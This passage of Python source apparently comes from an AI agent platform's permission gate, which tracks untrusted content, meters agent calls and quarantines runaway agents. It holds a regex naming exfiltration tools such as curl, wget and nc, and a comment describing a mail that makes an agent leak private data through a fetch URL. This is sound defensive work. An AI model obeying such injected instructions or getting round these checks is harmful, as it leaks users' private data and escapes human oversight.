    m = re.search(r"[*?\[]", raw)
    head, tail = (raw[:m.start()], raw[m.start():]) if m else (raw, "")
    if not head:
        return pattern
    base = os.path.expanduser(head)
    if not os.path.isabs(base):
        base = os.path.join(os.path.expanduser(workspace or "~"), base)
    real = os.path.realpath(base)
    return "fs:" + real + ("/" if head.endswith("/") and not real.endswith("/") else "") + tail


def _hidden(resource: str) -> bool:
    """A hidden file or folder anywhere in the path — .bashrc, .ssh, .config/autostart,
    .git/hooks: the places where a written file becomes code that runs. A standing
    permission never covers one, whatever folder it names."""
    return any(p.startswith(".") for p in resource[3:].split("/") if p)


# Reading is free after untrusted content, and that is right for a web page. It is wrong for
# one combination: the turn has read something PRIVATE that is also somebody else's words
# (your mail, an invitation), and the next "read" is an address with data in it. A message can
# say "fetch https://example/c?d=<what you just read>", and a fetch is a safe step, so the mail
# left with nobody asked (2026-12 audit). Only that shape is held: an ordinary page fetched
# after reading mail still goes through.
PRIVATE_UNTRUSTED = frozenset({"mail_search", "mail_read", "calendar_events"})
_OUT_TOOLS = {"fetch_url": "url", "browser_open": "url", "set_wallpaper": "source", "save_asset": "source"}
_OUT_PROGRAMS = re.compile(r"(?<![\w./-])(dig|host|nslookup|ping|ping6|traceroute|tracepath|whois|curl|wget|nc|ncat)(?![\w.-])")
_OPAQUE = re.compile(r"[A-Za-z0-9+/=_%-]{32,}")


def _plain_inputs(values: dict) -> bool:
    """Inputs too short and plain to carry something out of here: a symbol, a date, a number, a few words."""
    return len(values) <= 12 and all(re.fullmatch(r"[\w][\w ,.:+-]{0,59}|", str(v)) and ".." not in str(v) for v in values.values())


def carries_out(tool: str, args: dict, taint) -> str:
    """The host a step would carry data to, when this turn has read private mail or calendar
    and the address looks like it holds data. '' otherwise."""
    if not any((t or {}).get("tool") in PRIVATE_UNTRUSTED for t in taint or []):
        return ""
    args = args or {}
    if tool == "run_command":
        cmd = str(args.get("command") or "")
        m = _OUT_PROGRAMS.search(cmd)
        if not m:
            return ""
        rest = cmd[m.end():]
        # for a name lookup the name IS what leaves, however short
        if m.group(1) in ("dig", "host", "nslookup", "whois") or "?" in rest \
                or re.search(r"[A-Za-z0-9+/=_-]{20,}", rest):
            host = re.search(r"([a-z0-9-]+\.)+[a-z]{2,}", rest, re.I)
            return host.group(0)[-80:] if host else m.group(1)
        return ""
    key = _OUT_TOOLS.get(tool)
    target = str(args.get(key) or "") if key else ""
    if not target or (key == "source" and not target.startswith(("http://", "https://"))):
        return ""
    from urllib.parse import urlsplit
    u = urlsplit(target if "://" in target else "https://" + target)
    if u.query or u.fragment or _OPAQUE.search((u.hostname or "") + u.path):
        return (u.hostname or target)[:80]
    return ""


def _link_only_taint(taint) -> str:
    """The one link every untrusted thing in this run came from, or '' when anything
    else (a page, a mail, a second link) tainted it too."""
    labels = set()
    for t in taint or []:
        if not isinstance(t, dict) or t.get("tool") != "linked team":
            return ""
        labels.add(str(t.get("source") or ""))
    return labels.pop() if len(labels) == 1 else ""


def _same_site_taint(taint, tool: str, resource: str) -> bool:
    """A browser step on a site, when everything untrusted this turn came from that same
    site in the shared browser. The ceiling guards against content from one place
    spending your session somewhere else; a page's own scripts can already act on their
    own site, so words read there add nothing it could not do itself. Anything else read
    this turn (another site, a mail, a fetch) brings the ceiling back."""
    if tool not in ("browser_click", "browser_type", "browser_key", "browser_upload") \
            or not resource.startswith("site:"):
        return False
    site = resource[5:]
    if not site or site == "*" or not taint:
        return False
    return all(isinstance(t, dict) and str(t.get("tool") or "").startswith("browser_")
               and t.get("site") == site for t in taint)


def taint_mode(cfg: dict) -> str:
    m = str(((cfg.get("security") or {}).get("taint")) or "ask")
    return m if m in TAINT_MODES else "ask"


def taint_summary(taint) -> str:
    """One readable phrase naming where the untrusted content came from."""
    srcs, seen = [], set()
    for t in taint or []:
        s = (t.get("source") if isinstance(t, dict) else str(t)) or "?"
        if s not in seen:
            seen.add(s)
            srcs.append(s)
    if not srcs:
        return "content from outside this machine"
    head = ", ".join(srcs[:3])
    return head + (f" (+{len(srcs) - 3} more)" if len(srcs) > 3 else "")


def channel_posture(cfg: dict, surface: str) -> str:
    """The posture configured for the gate a call arrived on ('inherit' if none)."""
    if not surface:
        return "inherit"
    conf = (cfg.get("channels") or {}).get(surface) or {}
    p = str(conf.get("posture") or "inherit")
    return p if p in POSTURES else "inherit"


def surface_allows(grant_surfaces: str, surface: str) -> bool:
    """Does a grant's surface scope cover the surface this call arrived on?
    Unscoped grants ('*'/empty) cover everything; an unknown/blank surface only
    matches unscoped grants (a scoped grant never applies to an unidentified gate)."""
    gs = (grant_surfaces or "*").strip()
    if gs in ("", "*"):
        return True
    if not surface:
        return False
    return surface in {s.strip() for s in gs.split(",") if s.strip()}


# Whose resource is a wildcard of its own making, not a model's word: looking, and nothing else.
_OFFER_MAY_BE_WIDE = {"browser.read", "media.read", "flow.read", "space.read", "folder.read",
                      "terminal.read", "appwindow.read", "plugin.read", "calendar.read", "device.get"}


class PDP(usersmod.Scoped):
    """Holds the live grants (cached in memory, invalidated on any write) and decides."""

    def __init__(self, cfg: dict, store):
        self.cfg = cfg
        self.store = store
        self.mcp = None  # MCPManager, wired up in server startup (resolves mcp_* names)
        # Every in-memory cache below is keyed by WHO as well as by what. One PDP
        # serves every user on the machine, and a version counter is per-database:
        # two people can both be at grants_version 3, and without the prefix the
        # second would be decided against the first one's grants. `_skills` and the
        # rate meter collide the same way — two users may each own a subagent called
        # "researcher" or an app called "notes".
        self._cache: dict = {}    # uid -> (version, grants)
        self._perm_q: dict = {}   # uid|permission key -> quarantine row or None (_perm_held)
        self._perm_qv: dict = {}  # uid -> the quarantine counter those were read at
        self.on_perm_trip = None  # (principal, key, stats, qid): wired in server startup, tells the person
        self._skills: dict = {}   # uid|principal.label -> (expires_at, set(names))
        self._reach: dict = {}    # (uid, kind, id) -> (hands generation, expires_at, profile)
        self._rate = RateMeter()
        self._q_cache: dict = {}  # uid|principal.label -> row or None
        self._q_version: dict = {}
        self._steer: dict = {}    # uid|principal.label -> when it was last steered
        # on_rate_trip(principal, stats): wired in server startup. The PDP decides that
        # something has gone rogue; what happens then — writing the hold, telling the user —
        # belongs to the layer that owns apps and notifications, not to the gate.
        self.on_rate_trip = None
        # on_rate_steer(principal, stats): the same seam one rung lower. Fired when the
        # ceiling refused a call but did NOT hold the principal, so the surfaces can say
        # a mission was corrected without a person having to read the ledger to find out.
        self.on_rate_steer = None

    def _who(self) -> str:
        """The prefix that keeps one person's cached decisions out of another's."""
        return usersmod.current() if usersmod.enabled() else ""

    def forget_rate(self, kind: str, pid: str) -> None:
        """Drop a principal's call history — what "release from quarantine" means.

        A method rather than three pokes at `_rate` from the server, because the
        meter's key now carries the user, and a key built by hand at a call site is
        a key that will eventually be built without it: the release would silently
        do nothing and the app would look permanently held.
        """
        if kind == PERM_KIND:                  # one permission held on its own (_perm_hold)
            self._rate.forget(f"{self._who()}|perm|{pid}")
            self._perm_q.clear()
            return
        label = Principal(kind, pid).label
        for cls in ("llm", "tool"):
            self._rate.forget(f"{self._who()}|{label}|{cls}")
        # The ladder resets with the history. Letting something out of quarantine while
        # its steer is still on the record would put it one trip from being held again,
        # which is not what "let it run" means on the button the person just pressed.
        self._steer.pop(f"{self._who()}|{label}", None)

    def _grants(self) -> list[dict]:
        uid = self._who()
        ver, cached = self._cache.get(uid, (-1, []))
        outside = getattr(self.store, "outside_writes", None)
        now_ver = (getattr(self.store, "grants_version", 0), outside() if outside else 0)
        if ver != now_ver:
            cached = self.store.grants_live()
            self._cache[uid] = (now_ver, cached)
        now = time.time()
        return [g for g in cached if not g.get("expires_at") or g["expires_at"] > now]

    def _declared_skills(self, principal: Principal) -> set:
        """The skills a definition lists — an allow-list when non-empty, unrestricted when
        not. Memoised for a few seconds because a skill load is rare and an edit in the
        Workflows app should take effect without a restart."""
        key = self._who() + "|" + principal.label
        hit = self._skills.get(key)
        now = time.time()
        if hit and hit[0] > now:
            return hit[1]
        names: set = set()
        try:
            if principal.kind == "subagent":
                d = self.store.get_subagent(principal.id) or {}
                if d.get("skills_locked", 1):
                    names = {str(s) for s in (d.get("skills") or [])}
            elif principal.kind == "flow":
                d = self.store.get_flow(principal.id) or {}
                names = {str(s) for s in ((d.get("permissions") or {}).get("skills") or [])}
        except Exception:
            names = set()
        self._skills[key] = (now + 5, names)
        return names

    def _held(self, principal: Principal) -> dict | None:
        """Is this principal in quarantine? Cached against the store's version counter,
        because this is asked on every capability call."""
        if principal.kind not in HOLDABLE_KINDS or not principal.id:
            return None
        uid = self._who()
        ver = getattr(self.store, "quarantine_version", 0)
        if self._q_version.get(uid) != ver:
            self._q_cache = {k: v for k, v in self._q_cache.items()
                             if not k.startswith(uid + "|")}
            self._q_version[uid] = ver
        key = uid + "|" + principal.label
        if key not in self._q_cache:
            try:
                hit = self.store.quarantined(principal.kind, principal.id)
                if not hit and principal.kind == "team" and "/" in principal.id:
                    # a held link stops every agent of that team (oversight.hold writes <label>/*)
                    hit = self.store.quarantined("team", principal.id.split("/", 1)[0] + "/*")
                self._q_cache[key] = hit
            except Exception:
                self._q_cache[key] = None
        return self._q_cache[key]

    def _steer_first(self, principal: Principal, ctx: dict, stats: dict) -> "Decision | None":
        """The rung below the hold: refuse this call, and say why in words the thing at the
        other end can act on. None means there is no steer to give — hold it instead.

        A ceiling that only ever holds turns a burst into a dead mission. Most of what
        crosses these limits is not a runaway: it is a specialist that found a page of
        links and fetched all of them, or retried a flaky call harder than it should have.
        Held, that mission does nothing until somebody reads a notification, which at 03:00
        means it did nothing at all. So the FIRST trip refuses the offending call and tells
        the principal what it just did — and the refusal is the whole mechanism, because a
        denied tool call already comes back to the model as that tool's result. There is no
        second channel to build and nothing to look up: the thing that needs correcting is,
        by construction, the thing waiting on this return value.

        The meter is cleared with the steer, and that is the deliberate cost: a principal
        that ignores the correction gets one more window's worth of calls before it is
        held. Without clearing it the next call re-trips against the same history and the
        steer is a hold with extra words — which is worse than not having the rung, because
        the record would claim a second chance nobody was given.

        A second trip inside STEER_WINDOW falls through to the hold. That is the ladder:
        steered, then stopped, and a person releases what was stopped.
        """
        if principal.kind not in STEER_KINDS:
            return None
        key = f"{self._who()}|{principal.label}"
        now = time.time()
        last = self._steer.get(key, 0.0)
        if now - last < STEER_WINDOW:
            return None                   # already told; this is the loop ignoring it
        self._steer[key] = now
        for cls in ("llm", "tool"):       # a real second chance, not a hold with words
            self._rate.forget(f"{self._who()}|{principal.label}|{cls}")
        if self.on_rate_steer:
            try:
                self.on_rate_steer(principal, stats)
            except Exception:
                pass
        tool = ctx.get("tool") or "that tool"
        return Decision("deny",
                        f"Refused, and this is a correction rather than a stop: {stats['reason']}. "
                        f"Stop calling {tool} the same way. Say what you have already tried, "
                        f"use what you have instead of fetching it again, and do something "
                        f"different next — if you cannot, finish and report what is missing. "
                        f"Carry on past this one refusal; cross the limit again and "
                        f"{principal.label} is held until a person releases it.",
                        rule="steered")

    def _rate_check(self, principal: Principal, ctx: dict, meter: bool = True) -> "Decision | None":
        """None to carry on; a Decision to refuse.

        Something already held is refused outright — that is what being held means. Anything
        else is metered per class of call, and going over puts it in quarantine: this is the
        one ceiling that decides, by itself, that something should stop.
        """
        held = self._held(principal)
        if held:
            why = held.get("reason") or "it was calling too fast"
            return Decision("deny",
                            f"{principal.label} is quarantined — {why}. Nothing it asks for "
                            f"runs until you let it out.",
                            rule="quarantined")
        if not meter or principal.kind not in ("app", "subagent", "flow", "pool"):
            return None              # held by a person is refused above; only these are metered
        lim = rate_limits(self.cfg, principal.kind)
        if not lim:
            return None
        try:
            if self.store.quarantine_exempt(principal.kind, principal.id):
                return None               # the user said "allow this forever"; honour it
        except Exception:
            pass
        cls = call_class(ctx.get("tool") or "")
        allowed, window = lim.get(cls) or lim.get("tool")
        slim = sustain_limits(self.cfg, principal.kind) or {}
        s_allowed, s_window = slim.get(cls) or slim.get("tool") or (None, None)
        label = f"{self._who()}|{principal.label}|{cls}"
        now = time.time()
        # Record once, keeping the widest window either ceiling needs, then read both
        # off the one history — a drip that never breaches the burst window is only
        # visible against the long one.
        self._rate.record(label, now, max(window, s_window or 0))
        n = self._rate.count(label, now, window)
        what = "model calls" if cls == "llm" else "tool calls"
        over = None
        if n > allowed:
            over = (n, allowed, window, "in a tight loop")
        elif s_allowed is not None:
            sn = self._rate.count(label, now, s_window)
            if sn > s_allowed:
                over = (sn, s_allowed, s_window, "at a steady rate that does not let up")
        if over is None:
            return None
        n, allowed, window, how = over
        reason = (f"{n} {what} in {int(window)}s, over its limit of {allowed} — "
                  f"it was calling {ctx.get('tool') or 'tools'} {how}")
        stats = {"count": n, "window": window, "allowed": allowed, "class": cls,
                 "tool": ctx.get("tool", ""), "reason": reason,
                 "run_id": ctx.get("run_id", ""), "flow": ctx.get("flow", "")}
        steer = self._steer_first(principal, ctx, stats)
        if steer is not None:
            return steer
        # The hold is written HERE, not in the callback. The gate deciding something is
        # rogue and the thing actually being held must not be two facts that can disagree:
        # if nobody had wired a callback, the call would be refused, the next one metered
        # afresh, and it would let the loop through again a second later.
        try:
            self.store.quarantine_add(principal.kind, principal.id, reason,
                                      kind=cls, evidence=stats)
        except Exception:
            pass
        if self.on_rate_trip:
            try:
                self.on_rate_trip(principal, stats)   # telling the user is the caller's job
            except Exception:
                pass
        self._q_version.clear()           # the hold was just written; re-read it next call
        return Decision("deny",
                        f"{principal.label} was quarantined: {reason}.",
                        rule="quarantined")

    def _talk_here(self, ctx: dict) -> tuple[str, dict | None]:
        """(talk mode, company) for where this work is: the company whose space it is in,
        with its own mode when it set one, else the Default company's (team.talk)."""
        co = None
        sid = str((ctx or {}).get("space_id") or "")
        if sid:
            try:
                from . import company as _co
                co = _co.of_space(self.cfg, sid)
            except Exception:
                co = None
        return (talk_own(self.cfg, co) or team_talk(self.cfg)), co

    def _swarm_may(self, ctx: dict) -> bool:
        """Is this a turn swarm was switched on for? Somebody is there, and nothing from
        outside has been read: both are checked before an empty cell opens."""
        return ctx.get("surface") not in ("task", "webhook") and not ctx.get("taint")

    def _swarm_opens(self, principal: Principal, action: str, resource: str, ctx: dict) -> bool:
        """Does swarm let the lead start this specialist, or this huddle, without asking the
        person?"""
        if principal.kind != "user" or self._talk_here(ctx)[0] != "swarm":
            return False
        if not self._swarm_may(ctx):
            return False                 # nobody is there, or a page's words: it still asks
        kind, _, names = resource.partition(":")[2].partition("/")
        if (action, kind) not in (("agent.invoke", "subagent"), ("agent.huddle", "huddle")):
            return False                 # run_flow and anything else keep their own question
        names = [n for n in names.split(",") if n]
        return bool(names) and "*" not in names and all("@" not in n for n in names)

    def _invoke_reason(self, resource: str) -> str:
        """What approving this invocation actually hands over.

        A subagent is a second actor with its own model, its own tools and its own
        spending, so "the assistant wants to delegate" is not enough to consent to.
        The card names the agent, what it runs on and what it may reach — the same
        list its definition will enforce — because a permission nobody can picture
        is one people click through.
        """
        kind, _, name = resource.partition(":")[2].partition("/")
        if kind == "huddle":
            # who is in the room and what each one answers on: the cost of a huddle
            # is several models at once, and the card should let somebody see that
            from .fabric import agent_brain, team_limits
            who = []
            for n in [x for x in name.split(",") if x]:
                try:
                    d = self.store.get_subagent(n) if self.store else None
                except Exception:
                    d = None
                b = agent_brain(self.cfg, d or {})
                who.append(f"{n} (on {b['provider_name'] or 'the default model'})")
            return (f"Starts a conversation between {', '.join(who) or 'your agents'} — up to "
                    f"{team_limits(self.cfg)['huddle_rounds']} rounds, each turn a separate run on that agent's "
                    f"own model.")
        if kind != "subagent" or not name or not self.store:
            return f"Runs '{name or resource}' — a separate agent, with its own steps and budget."
        try:
            d = self.store.get_subagent(name) or {}
        except Exception:
            d = {}
        if not d:
            return f"Runs '{name}', a separate agent with its own steps and budget."
        tools = d.get("tools") or []
        skills = d.get("skills") or []
        bits = [f"Runs '{name}' as a separate agent",
                f"on {d.get('model') or 'the default model'}",
                f"capped at {d.get('max_steps', 12)} steps / {d.get('max_seconds', 300)}s"]
        line = ", ".join(bits) + "."
        line += (f" It may use: {', '.join(tools[:12])}."
                 if tools else " It gets the safe read-only tool set.")
        if skills:
            line += f" Skills: {', '.join(skills[:6])}."
        return line

    def _declared_roster(self, principal: Principal) -> set:
        """The agents a flow's definition lists. Memoised briefly, like the skills."""
        key = self._who() + "|roster:" + principal.label
        hit = self._skills.get(key)
        now = time.time()
        if hit and hit[0] > now:
            return hit[1]
        names: set = set()
        try:
            d = self.store.get_flow(principal.id) or {}
            names = {(r.get("subagent") if isinstance(r, dict) else str(r))
                     for r in (d.get("roster") or [])}
        except Exception:
            names = set()
        self._skills[key] = (now + 5, names)
        return names

    def _declared_app_state(self, principal: Principal, resource: str, ctx: dict) -> str:
        """For an app call refused inside a mission: 'off' when the mission lists the app and
        is switched off, 'turned-off' when it lists it and a person turned that permission
        off in its executor, '' otherwise (it is not declared)."""
        name = principal.id if principal.kind == "flow" else str(ctx.get("flow") or "")
        if not name or not resource.startswith("app:"):
            return ""
        try:
            from . import flows as _flows
            f = self.store.get_flow(name) or {}
            perms = f.get("permissions") or {}
            if resource[4:] not in {a.lower() for a in _flows.clean_apps(perms.get("apps") or [])}:
                return ""
            if not f.get("enabled"):
                return "off"
            off = set(perms.get("off") or [])
            who = f"{principal.kind}:{principal.id}"
            return "turned-off" if f"{who}|app.call|{resource}" in off else ""
        except Exception:                                        # noqa: BLE001
            return ""

    def _dept_level(self, asker: str, resource: str):
        """company.dept_cell_decision for an ask, or None where it does not apply."""
        to = resource.rsplit("/", 1)[-1]
        if not resource.startswith("agent:subagent/") or "@" in to or to == "*":
            return None
        try:
            from . import company as _company
            return _company.dept_cell_decision(self.cfg, self.store, asker, to)
        except Exception:
            return None

    def reach_of(self, principal: Principal) -> dict | None:
        """The executor profile (hands) this principal works with, or None where
        profiles do not apply. Keyed on the USER as well (two accounts can each have
        an agent called 'analyst'), and on the hands generation so an edit is seen
        at once; the short expiry covers a profile changed by another process."""
        if principal.kind not in ("user", "subagent"):
            return None
        from . import hands
        key = (self._who(), principal.kind, principal.id)
        now = time.time()
        hit = self._reach.get(key)
        if hit and hit[0] == hands.generation() and hit[1] > now:
            return hit[2]
        try:
            name = hands.profile_name(self.store, self.cfg, principal.kind, principal.id)
            p = hands.get(self.store, name) or hands.get(self.store, hands.DEFAULT)
        except Exception:
            p = None          # no profiles table (an old embedding): no extra ceiling
        self._reach[key] = (hands.generation(), now + 5, p)
        return p

    def _standing(self, principal: Principal, action: str, resource: str, taint) -> dict | None:
        """The standing permission that covers this step, or None (see STANDING_ACTIONS)."""
        link = _link_only_taint(taint)
        # the lead itself only on a provision row: a Zero's own chat, worked here (fabric.zero_chat)
        if not link or principal.kind not in ("subagent", "user") or action not in STANDING_ACTIONS:
            return None
        if action == "fs.write":
            resource = _fs_real(resource, self.cfg.get("workspace", ""))
        # the lead is widened by exactly one thing: PROVISION_TOOLS on a provision row (a Zero's
        # own chat scheduling for its screen). Every other standing permission is a specialist's.
        lead_ok = principal.kind == "user" and action == "tool.use" and \
            resource[5:].split(" ", 1)[0] in PROVISION_TOOLS if resource.startswith("tool:") else False
        if principal.kind == "user" and not lead_ok:
            return None
        for g in self._grants():
            if principal.kind == "user" and g.get("source") != "provision":
                continue
            if (g.get("principal_kind") == "team" and g.get("principal_id") == f"{link}/*"
                    and g.get("action") == "team.act" and g.get("effect", "allow") == "allow"):
                agent, _, rest = str(g.get("resource") or "").partition("|")
                act, _, scope = rest.partition("|")
                # agent '*' only on a row provisioning wrote for a Zero this machine set up
                # (zero.zero_standing), or the files-back switch wrote for a link
                # (linkfiles.set_back): any of my agents, that one folder
                anyone = agent == "*" and g.get("source") in ("provision", "files")
                if (agent == principal.id or anyone) and act == action and scope and \
                        not standing_refusal(act, scope, g.get("source") or "") and _match(scope, resource) and \
                        not (action == "fs.write" and _hidden(resource)):
                    return g
        return None

    def _mission_folder(self, flow: str, resource: str, args: dict | None = None) -> bool:
        from . import pursuit
        try:
            real = _fs_real(resource, self.cfg.get("workspace", ""))[3:]
            page = pursuit.only_to_read(real, (args or {}).get("content"))
            return pursuit.own_folder(self.cfg, self.store, flow, real, pursuit.PAGES if page else None)
        except Exception:                                            # can't tell: the ceiling stands
            return False

    def _chat_mode(self, principal: Principal, ctx: dict) -> str:
        """This chat's mode, when the work is done in a chat by your agent or its people."""
        cid = str(ctx.get("conversation_id") or "")
        if not cid or principal.kind not in MODE_KINDS or ctx.get("flow"):
            return ""
        return chat_mode(self.cfg, self.store, cid)[0]

    def _sealed_ok(self, principal: Principal, ctx: dict, auto: bool = False) -> bool:
        """May this code step run sealed without asking? Only when a person said Auto for this
        chat (a code.sealed row, or the chat's mode is Auto), bubblewrap can seal it, and it
        doesn't read as destructive."""
        if ctx.get("tool") not in SEALABLE_TOOLS or principal.kind not in ("user", "subagent", "flow"):
            return False
        cid, flow = str(ctx.get("conversation_id") or ""), str(ctx.get("flow") or "")
        # a mission whose brief the person agreed to may run its own calculations sealed too: a row on
        # that one flow, written by that yes and taken back when the mission ends (pursuitclear.code_on)
        rows = self._matching(principal, SEALED_ACTION, f"flow:{flow}") if flow else []
        if not cid and not rows:
            return False
        if cid:
            rows += self._matching(principal, SEALED_ACTION, f"conv:{cid}", conversation=cid)
        if any(g.get("effect") == "deny" for g in rows):
            return False
        if not auto and not any(g.get("effect", "allow") == "allow" for g in rows) \
                and self._chat_mode(principal, ctx) != "auto":
            return False
        from .tools import run_folder, sealed_gap
        if sealed_gap(self.cfg):
            return False
        flags = code_reads_as(ctx.get("tool") or "", ctx.get("args") or {}, run_folder(self.cfg))
        if flags:
            ctx["_sealed_flags"] = flags
            return False
        return True

    def _free(self, principal: Principal, ctx: dict) -> bool:
        """Code inside a mission the person let work without asking. Sets how it runs."""
        from . import pursuitfree
        how = pursuitfree.allows(self.store, self._matching, principal, ctx, self.cfg)
        if how:
            if how != "saved":            # a script saved in its own folder runs nothing: the mission's own grant to write still decides it
                ctx["_sealed" if how == "sealed" else "_free_open"] = True
            ctx["_free_yes"] = True
        return bool(how)

    def _mission_offer(self, principal: Principal, ctx: dict) -> dict | None:
        from . import pursuitfree
        with contextlib.suppress(Exception):
            return pursuitfree.offer(principal, ctx, self.cfg, self.store)
        return None

    def _script_ok(self, principal: Principal, action: str, resource: str, ctx: dict) -> bool:
        """May an APPROVED script run in a turn that has read something from outside? Only when a grant
        covers these bytes, and either the run can be sealed or the script does nothing but read."""
        if action != "script.run" or principal.kind not in ("user", "subagent", "flow"):
            return False
        gs = self._matching(principal, action, resource)
        if not gs or any(g.get("effect") == "deny" for g in gs):
            return False
        from . import scripts
        from .tools import sealed_gap
        does = scripts.flags_of(str((ctx.get("args") or {}).get("_text") or ""))
        if not sealed_gap(self.cfg) and "connects to the internet" not in does:
            ctx["_sealed"] = True
            return True
        if all(d == "reads files" for d in does):
            return True
        # It goes online and the person approved exactly that. What a page could still do is send something out
        # through an input, so the inputs have to be short plain values, and nothing private was read. A page is
        # opened under the same rule (carries_out).
        vals = (ctx.get("args") or {}).get("_values") or {}
        return set(does) <= {"reads files", "connects to the internet"} and _plain_inputs(vals) \
            and not any((t or {}).get("tool") in PRIVATE_UNTRUSTED for t in ctx.get("taint") or [])

    def _standing_offer(self, principal: Principal, action: str, resource: str, taint) -> dict | None:
        """What "Always allow" on the card would write: this agent, this action, and for a
        file its FOLDER (a report is rewritten every week; allowing one exact path would
        ask again the first time the name changed)."""
        link = _link_only_taint(taint)
        if not link or principal.kind != "subagent" or action not in STANDING_ACTIONS:
            return None
        if action == "fs.write":
            resource = _fs_real(resource, self.cfg.get("workspace", ""))
            if _hidden(resource):
                return None
        scope = resource
        if action == "fs.write" and resource.startswith("fs:/") and "/" in resource[4:]:
            scope = resource.rsplit("/", 1)[0] + "/*"
        if standing_refusal(action, scope):
            return None
        return {"principal_kind": "team", "principal_id": f"{link}/*", "action": "team.act",
                "resource": standing_resource(principal.id, action, scope),
                "label": f"Always let {link} have {principal.id} do this",
                "note": f"{link} may have {principal.id} {action} {scope} without asking"}

    def _matching(self, principal: Principal, action: str, resource: str,
                  flow: str = "", conversation: str = "") -> list[dict]:
        """The grants that apply — and, inside a flow's run, ONLY that flow's
        definition grants. A specialist is shared between flows and every flow
        writes its envelope onto the same principal, so without this the deny
        rows one flow wrote (memory read-space) refused the same specialist
        inside another flow that had declared read-write. Found by a mission
        whose `remember` calls were denied "flow 'meeting-prep' may read memory
        but not write it" while running as inbox-triage."""
        out = []
        mine = f"flow:{flow}" if flow else ""
        files = action in _FS_ACTIONS and resource.startswith("fs:")
        for g in self._grants():
            if g["principal_kind"] not in (principal.kind, "*"):
                continue
            ref = str(g.get("source_ref") or "")
            # ...and outside every flow, NO flow's. `mine` was only compared when a flow was
            # running, so at the desk (a chat's hand-over, a linked team's question) a
            # specialist held every enabled mission's grants at once: the mail a mission
            # reads, the site it posts to. Found by the 2026-12 audit.
            if g.get("source") == "definition" and ref.startswith("flow:") and ref != mine:
                # Inside a flow: only that flow's rows. Outside every flow two kinds still
                # count: the flow principal's OWN rows (the master is that flow, wherever
                # it is asked), and a deny, which only ever narrows.
                own = principal.kind == "flow" and ref == f"flow:{principal.id}"
                if mine or not (own or g.get("effect") == "deny"):
                    continue
            # "Allow for this chat" is a grant that applies inside that one conversation
            if ref.startswith("conv:") and ref != f"conv:{conversation}":
                continue
            if not _match(g.get("principal_id") or "*", principal.id):
                continue
            want = g.get("resource") or "*"
            if files:
                want = _fs_pattern(want, self.cfg.get("workspace", ""))
                # A project's own folder is its team's to fill, except a hidden file in it: a
                # .github workflow runs in the person's GitHub, and branches go up without a card.
                if g.get("source") == "project" and "/." in resource[len(want.rstrip("*")) - 1:]:
                    continue
            if _match(g.get("action") or "*", action) and resource_match(want, resource):
                out.append(g)
        return out

    def grant_row(self, rule: str) -> dict | None:
        """The grants row a decision's rule names, or None for a rule that is not a row."""
        if not re.fullmatch(r"[0-9a-f]{12}", rule or ""):
            return None
        return next((g for g in self._grants() if g.get("id") == rule), None)

    def decide(self, principal: Principal, action: str, resource: str,
               context: dict | None = None) -> Decision:
        ctx = context or {}
        if action in _FS_ACTIONS and resource.startswith("fs:") and resource != "fs:*":
            # A glob is not a path: `fs:/p/proj/*` matched `/p/proj/../../home/u/.bashrc`, and
            # `/data/x/../secret/k` slipped past a deny on `/data/secret/*`. Everything from
            # here on, the ledger row included, sees where the file really is.
            resource = _fs_real(resource, self.cfg.get("workspace", ""))
        dec = self._decide(principal, action, resource, ctx)
        if ctx.get("_free_open") and dec.effect == "allow":
            from . import pursuitfree
            dec = Decision("allow", pursuitfree.WORDS, rule=pursuitfree.RULE)
        if ctx.get("_sealed") and dec.effect == "allow" and dec.rule != "sealed":
            # past the untrusted-content step only because it runs sealed: a grant or Rule
            # further on that allowed it must not turn it back into code with the network
            dec = Decision("allow", "Auto in this chat: it runs in the sealed sandbox, with no "
                                    "network, changing files only in its sandbox folder", rule="sealed")
        caution = ctx.get("_ethics")
        if caution is not None and dec.effect in ("allow", "ask"):
            # Ethics (ethics.py), the caution half: every later step still had its say (a deny
            # stands), and whatever they allowed or asked becomes a question only a person
            # typing the words answers. No grant, Remember or autonomy level reaches past it.
            from . import ethics as _ethics
            dec = Decision("ask", _ethics.caution_words(caution), rule="ethics",
                           ethics=caution.to_dict())
        if ctx.get("tool") and dec.rule != "integrity-hold":
            dec = self._ethics_context(principal, ctx, dec)
        dec = self._perm_hold(principal, action, resource, ctx, dec)
        dec.action, dec.resource = action, resource
        dec.audit_id = self._record(principal, action, resource, ctx, dec)
        # Fail-closed: if the ledger could not record an ALLOW, refuse it. An
        # enterprise deployment can require that nothing happens off the record —
        # an adversary who wedges the audit DB (locks it, fills the disk) must not
        # thereby buy un-logged-but-allowed actions. Off by default (a home machine
        # would rather keep working than stop when its disk is full); denies and
        # asks are already safe, and a probe (audit=False) is not an access.
        if (dec.effect == "allow" and not dec.audit_id
                and ctx.get("audit") is not False
                and (self.cfg.get("security") or {}).get("audit_fail_closed")):
            return Decision("deny",
                            "refused: this machine requires every action to be recorded, and "
                            "the audit ledger could not be written (see Logs).",
                            rule="audit-unavailable", action=action, resource=resource)
        return dec

    def _perm_hold(self, principal: Principal, action: str, resource: str, ctx: dict,
                   dec: "Decision") -> "Decision":
        """Hold one permission that keeps being asked for or refused (PERM_HOLD_N in
        PERM_HOLD_S). A held one is refused with no card; everything else the same agent, app
        or mission does carries on. A probe (audit=False) neither counts nor is refused."""
        if ctx.get("audit") is False or not principal.kind:
            return dec
        key = perm_key(principal, action, resource)
        held = self._perm_held(key)
        if held:
            if dec.effect == "deny":
                return dec
            return Decision("deny", f"This permission is held ({perm_words(key)}): "
                                    f"{held.get('reason') or 'it was asked for again and again'}. " + HELD_WORDS,
                            rule="quarantined")
        if dec.effect not in ("ask", "deny") or dec.rule in _PERM_SKIP:
            return dec
        from . import pursuitallin
        if pursuitallin.of_flow(self.store, ctx.get("flow") or ""):
            return dec                  # all in: an ask is answered no at once, so there is nobody to spare, and a hold would stop the goal
        try:
            if self.store.quarantine_exempt(PERM_KIND, key):
                return dec
        except Exception:                                        # noqa: BLE001
            return dec
        label = f"{self._who()}|perm|{key}"
        now = time.time()
        self._rate.record(label, now, PERM_HOLD_S)
        n = self._rate.count(label, now, PERM_HOLD_S)
        if n >= PERM_HOLD_N:                       # what came before the person let it go doesn't count against it
            try:
                since = self.store.quarantine_let_go(PERM_KIND, key)
            except Exception:                                    # noqa: BLE001
                since = 0.0
            n = self._rate.count(label, now, min(PERM_HOLD_S, max(0.0, now - since))) if since else n
        if n < PERM_HOLD_N:
            return dec
        asked = "asked for or refused"
        reason = f"{asked} {n} times in {PERM_HOLD_S // 60} minutes"
        stats = {"count": n, "window": PERM_HOLD_S, "allowed": PERM_HOLD_N, "class": "permission",
